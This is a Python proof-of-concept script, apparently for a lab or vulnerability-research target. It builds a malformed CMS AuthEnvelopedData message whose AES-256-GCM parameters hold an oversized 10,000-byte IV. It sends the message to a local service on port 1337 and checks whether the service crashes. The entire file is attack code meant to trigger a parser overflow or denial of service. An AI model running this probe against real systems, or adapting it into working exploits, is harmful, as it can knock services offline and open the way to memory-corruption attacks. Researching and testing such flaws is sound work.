import socket
import struct

def der_len(length):
    if length < 128: return bytes([length])
    elif length < 256: return bytes([0x81, length])
    else: return bytes([0x82]) + struct.pack('>H', length)
def der_seq(data):  return bytes([0x30]) + der_len(len(data)) + data
def der_oid(o):     return bytes([0x06, len(o)]) + o
def der_int(val):   return bytes([0x02, 0x01, val])
def der_oct(data):
    if len(data) < 128: return bytes([0x04, len(data)]) + data
    elif len(data) < 256: return bytes([0x04, 0x81, len(data)]) + data
    else: return bytes([0x04, 0x82]) + struct.pack('>H', len(data)) + data
def der_ctx(tag, data, constructed=True):
    flag = 0xa0 if constructed else 0x80
    return bytes([flag | tag]) + der_len(len(data)) + data
def der_set(data):  return bytes([0x31]) + der_len(len(data)) + data

OID_AUTHENV    = bytes([0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x09, 0x10, 0x01, 0x17])
OID_DATA       = bytes([0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x07, 0x01])
OID_AES256_GCM = bytes([0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x01, 0x2e])

def mk_cms_iv(iv_bytes):
    gcm_params = der_seq(der_oct(iv_bytes) + der_int(12))
    alg_id = der_seq(der_oid(OID_AES256_GCM) + gcm_params)
    try:
        with open("src/recipient_infos.bin", "rb") as f: ri = f.read()
    except FileNotFoundError: ri = der_set(b'')
    eci = der_seq(der_oid(OID_DATA) + alg_id)
    mac = der_oct(b'M' * 16)
    body = der_seq(der_int(0) + ri + eci + mac)
    return der_seq(der_oid(OID_AUTHENV) + der_ctx(0, body))

def p32(x): return struct.pack('<I', x)

HOST = '127.0.0.1'
PORT = 1337

def send(cmd, data):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((HOST, PORT))
        s.sendall(bytes([cmd]) + p32(len(data)) + data)
        return s
    except ConnectionRefusedError:
        return None

def probe(payload):
    cms = mk_cms_iv(payload)
    s = send(0x02, cms)
    try:
        data = s.recv(1024)
        s.close()
        if not data: return True
        if b"NO" in data or b"OK" in data: return False
        return True
    except (ConnectionResetError, OSError):
        return True

crashed = probe(b'A' * 10000)
print(f"len 10000: {'CRASH' if crashed else 'OK'}")
